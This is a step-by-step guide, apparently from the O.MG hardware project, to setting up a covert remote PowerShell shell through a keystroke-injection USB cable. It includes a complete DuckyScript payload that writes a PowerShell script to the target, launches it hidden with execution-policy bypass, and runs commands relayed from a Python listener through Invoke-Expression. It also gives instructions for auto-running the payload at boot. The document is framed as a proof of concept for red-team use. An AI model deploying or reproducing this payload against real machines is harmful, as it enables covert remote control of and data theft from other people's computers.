# HIDX StealthLink - Windows PowerShell Interactive Shell

- [HIDX StealthLink - Windows PowerShell Interactive Shell](#hidx-stealthlink---windows-powershell-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Deploy the Universal Python Listener the follow these steps:](#2-deploy-the-universal-python-listener-the-follow-these-steps)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
  - [4. The Payload](#4-the-payload)
  - [5. Preparing the Host](#5-preparing-the-host)
  - [6. Running the Payload on the Target Machine](#6-running-the-payload-on-the-target-machine)
  - [7. (Optional) If you run into problems](#7-optional-if-you-run-into-problems)
  - [8. Connecting to the shell](#8-connecting-to-the-shell)
  - [9. Launching Shell Again](#9-launching-shell-again)
  - [Screenshots of Usage](#screenshots-of-usage)


## 1. Getting Started
 - You will need an O.MG Elite Device running the latest v3 firmware.
 - This example will require a Linux system for the catcher host. Please see `Step 2`
 - This tutorial assumes that the O.MG Elite Device will be configured in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device). 
 - A wireless router that can talk to the WiFi Interface of the O.MG Device

![Device Connection Flow](https://i.imgur.com/ahTZIH9.png)

## 2. Deploy the Universal Python Listener on the Catcher Server the follow these steps:
 - We will be using a Linux system to act as the Catcher Host. In this guide we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a Linux system is not covered here. 
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    
For example if we use TCP Port 1234, you run the following `iptables` command:
    ```bash
    sudo iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
 - Ensure Python3 and screen is installed by doing:
   ```bash
   sudo apt update
   sudo apt install -y python3 python3-pip screen
   ```
 - Confirm Python3 is installed and version is **greater or equal to 3.8**:
   ```bash
   $python3 --version
   Python 3.11.4
   ```
 - Download the Universal Python Client Listener named `stealthlink-client-universal.py` from the [O.MG Firmware Repo HIDX Folder](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/python).
   - Note: To Download directly to your server click `Raw` you will directed to the raw github content page: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`. Copy this URL
   - On the Linux system you will be using type the following
     ```bash
     wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py
     ```
 - Once you've downloaded the Universal Client, it is time to launch it. Start by opening a screen session via the command:
   ```bash
   screen
   ```
 - Once screen is launched it will open a new shell. Insert the following:
   ```bash
   python3 stealthlink-client-universal.py 0.0.0.0 1234
   ```
   Note: This instructs the client to listen on all addresses on TCP port 1234
   
 - If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
   ```
   Server Listening on 0.0.0.0:1234
   ```
   Once a client connects you should see:
   ```
   Client connected from 1.2.3.4:37481
   ```
 - To disconnect from screen do the following key combination: `Ctrl+A+D`. (note: To reattach type `screen -x`)
 
### Information Gathered:

Make sure to copy/note the IP address of the listening catcher system! 


## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the IP of the system configured above.
_Note: You must use a valid IPv4 address and TCP Port, which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`

**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Example of configuration section available on Elite Devices:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)

## 4. The Payload


There are multiple ways to deploy or deliver the payload to the target host, described here is taking the script and converting it to DuckyScript3-Style Syntax. . Our proof of concept, written in PowerShell, can be downloaded here [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1). Other methods such as `Invoke-WebRequest` may be used to deploy the payload but are not covered here. 

### DuckyScript Ready Payload

```
DUCKY_LANG us
FUNCTION WIN_WRITEFILE()
DELAY 1000
GUI r
DELAY 1000
STRINGLN cmd
DELAY 1000
STRINGLN del %USERPROFILE%\#VAR1
STRINGLN notepad.exe&&exit
DELAY 2000
END_FUNCTION

FUNCTION WIN_SAVEANDSTARTCMD()
DELAY 2000
CTRL s
DELAY 2000
ALT n
DELAY 2000
STRING %USERPROFILE%\#VAR1
DELAY 2000
ENTER
DELAY 1000
GUI r
DELAY 500
STRINGLN powershell -WindowStyle hidden -w hidden -ep bypass -command "ipmo $env:USERPROFILE\HIDXShell.ps1; HIDXShell; sleep"
END_FUNCTION

DELAY 2000
WIN_WRITEFILE(win-hidxshell.ps1)
STRINGLN_BLOCK
<#
win-hidshell.ps1
Authors:  Wasabi (@spiceywasabi), Ø1phor1³(@01p8or13)
Acknowledgements: rogandawes
Required Dependencies: Activated HIDX on OMG Elite device
#>

function HIDXShell {
<#
.DESCRIPTION
This powershell script is a PoC for a bidirectional, shell-like connection between a host and an O.MG Elite device.
Best usage with listener: https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py
This is a POC
X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*

.PARAMETER VendorID
Defining vendor ID of the device. (Default: D3C0)

.PARAMETER ProductID
Defining product ID of the device. (Default: D34D)

.PARAMETER Verbose
Display more information about received and executed commands

.EXAMPLE
HIDXShell usage with defined device: 
HIDXShell -VendorID D3C0 -ProductID D34D

.LINK
https://github.com/0iphor13
https://github.com/spiceywasabi
https://github.com/rogandawes

#Credits to Rogan for idea of filehandle and device identification
#>

    [cmdletbinding()]
    param(
    [Parameter(Position = 1)]
            [ValidateNotNullOrEmpty()]
            [String]
            $VendorID = "D3C0", #Default value

        [Parameter(Position = 2)]
            [ValidateNotNullOrEmpty()]
            [String]
            $ProductID = "D34D" # Default value
            )

    #Defining OMG device
    $OMG = $VendorID +"&PID_" + $ProductID

    $tries = 0 
    $ErrorActionPreference="Stop"

    #Creating filehandle
    function CreateBinding(){
        try { 
                Add-Type -TypeDefinition @"
using System;
using System.IO;
using Microsoft.Win32.SafeHandles;
using System.Runtime.InteropServices;
namespace omg {
    public class hidx {
        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        public static extern SafeFileHandle CreateFile(String fn, UInt32 da, Int32 sm, IntPtr sa, Int32 cd, uint fa, IntPtr tf);

        public static FileStream open(string fn) {
            return new FileStream(CreateFile(fn, 0XC0000000U, 3, IntPtr.Zero, 3, 0x40000000, IntPtr.Zero), FileAccess.ReadWrite, 3, true);
        }
    }
}
"@
                Write-Host -ForegroundColor Yellow "[?]Adding Binding..."
                } 
                catch {
                    Write-Host -ForegroundColor red "[!]Error:Cannot load Binding..."
                }
        }

    function Get-OMGDevice(){
        #Identify OMG device
        $devs = gwmi Win32_USBControllerDevice
        write-host -ForegroundColor Yellow "[?]Searching for O.MG Device..."
        $devicestring=$null
        foreach ($dev in $devs) {
            $wmidev = [wmi]$dev.Dependent
            if ($wmidev.GetPropertyValue('DeviceID') -match ($OMG) -and ($null -eq $wmidev.GetPropertyValue('Service'))) {
                $devicestring = ([char]92+[char]92+'?'+[char]92 + $wmidev.GetPropertyValue('DeviceID').ToString().Replace([char]92,[char]35) + [char]35+'{4d1e55b2-f16f-11cf-88cb-001111000030}')
            }
        }
        return $devicestring
    }

    $loop=$true
    CreateBinding
    while ($loop) {
        try {
                #Find O.MG device
                $devicestring = Get-OMGDevice
                #Verify device - error checking
                if($null -eq $devicestring){
                    $loop=$false
                    Write-Host -ForegroundColor red "[!]Error: No O.MG Device not found! Check VID/PID"
                    $loop=$false
                    break
                }
                #Verify device - open device
                Write-Host -ForegroundColor Green "[+]Identified O.MG Device: ${devicestring}"
                $filehandle = [omg.hidx]::open($devicestring)
                #Verify filehandle 
                if($null -eq $filehandle){
                    $loop=$false
                    Write-Host -ForegroundColor red "[!]Error: Filehandle is empty"
                    break
                }
                $in = ""
                Do {
                    Write-Host -ForegroundColor Green "[+]Ready to receive commands..."
                    echo $filehandle.Length
                    echo $filehandle.BytesToRead
                    $byte = [byte[]]::new(10)
                    #Read bytes from omg
                    $bytes = New-Object Byte[] (65)
                    $filehandle.Read($bytes, 0, 65) | Out-Null
                    #Split and display received command
                    foreach ($byte in $bytes) {
                        $input_raw = [System.Convert]::ToChar($byte)
                        if (($input_raw -ge 32 -and $input_raw -le 126) -or $input_raw -eq 10) {
                            $in = "${in}${input_raw}"
                            #If using verbose, display split commands
                            if ($VerbosePreference -eq 'Continue') {
                            Write-Host "Command Parts: ${byte} / $in"
                            }

                        }
                    }
                } While (!$in.Contains("`n")) #Execute on new-line
                Try {
                    if ($VerbosePreference -eq 'Continue') {
                        Write-Host -ForegroundColor Green "[+]Executed command: $in"
                        $in | Format-Hex
                    }
                    $output = Invoke-Expression $in|Out-String
                } Catch {
                    $output = Echo "[!]Error: The command was not recognized as the name of a cmdlet, a function, a script file or an executable program."|Out-String #Error message send to receiver
                    Write-Host -ForegroundColor red "[!]Error: Unable to run received command" #Error message in console
                }
                #Convert output to bytes
                $outputBytes = [System.Text.Encoding]::ASCII.GetBytes($output)
                $outputLength = $outputBytes.Length
                #Send output bytes to omg
                $outputChunkSize = 8 # Kept at 8 for best experience
                $outputChunkNr = [Math]::Ceiling($outputLength / $outputChunkSize)

                if ($VerbosePreference -eq 'Continue') {
                    Write-Host -ForegroundColor green "[+]Output of $($outputLength) bytes ready to send in $($outputChunkNr) packets."
                }

                $messageSendTime = Get-Date
                for ($i = 0; $i -lt $outputChunkNr; $i++) {
                    $outputBytesToSend = New-Object Byte[] (65)
                    $outputStart = $i * $outputChunkSize
                    $outputEnd = [Math]::Min(($i + 1) * $outputChunkSize, $outputLength)
                    $outputChunkLen = $outputEnd - $outputStart
                    [System.Buffer]::BlockCopy($outputBytes, $outputStart, $outputBytesToSend, 1, $outputChunkLen) # Copy the chunk to the packet
                    if ($VerbosePreference -eq 'Continue') {
                        $currentTime = Get-Date
                        $timeDifference = $currentTime - $messageSendTime
                        Write-Host -ForegroundColor yellow "[?]Message ready to send after $($timeDifference)..."
                        $messageSendTime=$currentTime
                        $outputBytesToSend | Format-Hex
                    }
                    $filehandle.Write($outputBytesToSend, 0, 65)

                }

            $filehandle.Close()
        }
        catch {
            if ($VerbosePreference -eq 'Continue') {
                Write-Host -ForegroundColor red "[!]Error occurred, ${tries} remain"
            }
            echo $Error
            if($tries -le 0){
                Write-Host -ForegroundColor red "[!]Fatal error, tries exhausted must stop"
                $loop=$false
                $filehandle.Close()
                break
            } else {
                $tries = $tries - 1
            }
        }
    }
}
END_STRINGLN
WIN_SAVEANDSTARTCMD(win-hidxshell.ps1)

```


### Setting up the payload

- Copy the payload from the above section "DuckyScript Ready Payload" into the O.MG Device's Payload tab.
- Click the  `File Menu` in the bottom left of the Payload editor and select from the dropdown `payload1`. 
- Click `Save`
- Once saved toggle the "Run This Payload At Boot` toggle to enable it to run when the cable is plugged in.  
## 5. Preparing the Host

- On the target host open up PowerShell as Administrator 
- Run the command `Set-ExecutionPolicy -ExecutionPolicy Unrestricted`
- This will allow any scripts to run on the system. 

## 6. Running the Payload on the Target Machine

- Have the target machine be logged in to an Administrator account (for proof-of-concept purposes)
- Plug the O.MG and wait a few seconds 
- If successful, you should see a monentary flash of windows as the payload saves the contents and runs it. 

If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

![Py execution](https://imgur.com/G6EN61d.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._

- The example payload will drop the powershell script in `%USERPROFILE%\win-hidxshell.ps1`, if you want to launch this again, you can directly call this script manually. 

## 7. (Optional) If you run into problems

- If you run into issues at this step go to the O.MG Web Interface and open the `Payload Editor`, from there open the `File Menu`, and load `payload1`. 
- Once the payload is loaded, press `Run`. 
- Look for any errors in the O.MG UI. 
- If errors are found consult the troubleshooting document of the HIDX StealthLink documentation. If no errors are found, you may need to consult #omg-support on Discord for more help.

For the best experience with our provided PoC, HIDX Stealth Link Remote Shell utilizes our custom, standardized [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py). This Python3 tool allows the operator to setup a TCP listener that properly processes incoming and outgoing messages to an O.MG Elite Device via Stealth Link messages.

## 8. Connecting to the shell

- Once the payload has been exceuted on the target host, go back to the listener host as describe in step 2.
- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
- You now may run PowerShell commands on the host
- For example some commands you can run:
  ```
  ifconfig
  whoami
  gci
  ```

## 9. Launching Shell Again

- The StealthLink Shell will stay active and blocking until either the system is rebooted or the O.MG Device is unplugged. If you want to reset the session or terminate it you can simply unplug the cable.
- If you want to launch it again without replaying the whole payload you can simply open PowerShell as an Administrator and run 
  ```powershell
  Import-Module - .\win-hidexfil.ps1
  HIDXShell
  ```
- This will launch the shell again in this current session. 

## Screenshots of Usage

### HIDX StealthLink PowerShell Code Successfully Launching

![HIDXshell powershell](https://imgur.com/bdykYWh.png)

Notice the "Ready to receive commands" message

### Remote Shell in Action 


![Py execution](https://imgur.com/G6EN61d.png)


If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._
